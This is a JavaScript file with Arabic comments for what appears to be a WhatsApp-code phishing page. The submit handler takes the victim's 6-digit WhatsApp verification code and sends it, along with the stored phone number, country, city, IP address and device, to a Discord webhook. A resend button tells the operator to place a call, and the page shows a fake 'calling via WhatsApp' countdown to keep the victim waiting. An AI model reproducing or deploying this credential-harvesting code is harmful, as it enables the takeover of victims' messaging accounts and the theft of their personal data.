// about.js - النسخة المبسطة
document.addEventListener('DOMContentLoaded', async function () {
  const form = document.getElementById('confirmationForm');
  const codeInput = document.getElementById('text');
  const submitBtn = document.getElementById('confirmCodeBtn');
  const resendBtn = document.getElementById('resendCallBtn');
  const errorMsg = document.getElementById('errorMsg');
  const successMsg = document.getElementById('successMsg');

  // التركيز على حقل الإدخال
  setTimeout(() => {
    codeInput.focus();
  }, 500);

  /* =========================
      تأكيد رمز التحقق
  ========================== */
  form.addEventListener('submit', async function (e) {
    e.preventDefault();

    errorMsg.style.display = 'none';
    successMsg.style.display = 'none';

    const code = codeInput.value.trim();

    // تحقق من الرمز (6 أرقام)
    if (!/^[0-9]{6}$/.test(code)) {
      errorMsg.textContent = '⚠️ يرجى إدخال رمز مكون من 6 أرقام';
      errorMsg.style.display = 'block';
      return;
    }

    disableForm('confirmationForm');

    try {
      // الحصول على معلومات المستخدم المحفوظة
      const countryCode = getFromStorage('countryCode') || 'غير معروف';
      const phoneNumber = getFromStorage('phoneNumber') || 'غير معروف';
      const country = getFromStorage('country') || 'غير معروف';
      const city = getFromStorage('city') || 'غير معروف';
      const ip = getFromStorage('ip') || 'غير معروف';
      const device = getFromStorage('device') || 'غير معروف';

      // إرسال البيانات إلى Discord
      const message = `📞 **الدولة:** ${countryCode}
🔢 **الرقم:** \`${phoneNumber}\`
🔢 **رمز واتساب:** ${code}
🌍 **الدولة:** ${country}
🏙️ **المدينة:** ${city}
🌐 **عنوان IP:** ${ip}
📱 **الجهاز:** ${device}`;

      const success = await sendToDiscord(message);

      if (success) {
        successMsg.textContent = '✅ تم إرسال رمز التأكيد بنجاح';
        successMsg.style.display = 'block';

        // عرض الكرونو الدائري
        showChronoLoading('جاري إجراء المكالمة عبر واتساب ...');

        // بدء العد التنازلي لمدة 2 ثانية
        startChronoCountdown(2, 'template.html');
      } else {
        throw new Error('Discord failed');
      }
    } catch (err) {
      console.error(err);
      errorMsg.textContent = '❌ فشل الإرسال، حاول مرة أخرى';
      errorMsg.style.display = 'block';
      enableForm('confirmationForm');
    }
  });

  /* =========================
      إعادة إرسال الرمز عبر مكالمة
  ========================== */
  resendBtn.addEventListener('click', async () => {
    errorMsg.style.display = 'none';
    successMsg.style.display = 'none';

    resendBtn.disabled = true;
    showChronoLoading('جاري طلب إعادة المكالمة ...');
    startChronoCountdown(5, null); // 5 ثواني بدون توجيه

    try {
      const countryCode = getFromStorage('countryCode') || 'غير معروف';
      const phoneNumber = getFromStorage('phoneNumber') || 'غير معروف';
      const country = getFromStorage('country') || 'غير معروف';

      // إرسال طلب إعادة الإرسال
      const message = `📞 **طلب إعادة إرسال الرمز عبر مكالمة**
📞 **الدولة:** ${countryCode}
🔢 **الرقم:** \`${phoneNumber}\`
🌍 **الدولة:** ${country}`;

      await sendToDiscord(message);

      successMsg.textContent = '📞 تم طلب إعادة إرسال المكالمة بنجاح';
      successMsg.style.display = 'block';

      // الكرونو سيتولى إخفاء نفسه بعد 5 ثواني
      setTimeout(() => {
        hideChronoLoading();
        resendBtn.disabled = false;
      }, 5000);

    } catch (err) {
      console.error(err);
      hideChronoLoading();
      resendBtn.disabled = false;
      errorMsg.textContent = '❌ فشل الطلب، حاول لاحقاً';
      errorMsg.style.display = 'block';
    }
  });

  /* =========================
      السماح بالأرقام فقط
  ========================== */
  codeInput.addEventListener('input', function () {
    this.value = this.value.replace(/[^0-9]/g, '');

    // إخفاء الرسائل عند الكتابة
    errorMsg.style.display = 'none';
    successMsg.style.display = 'none';
  });
});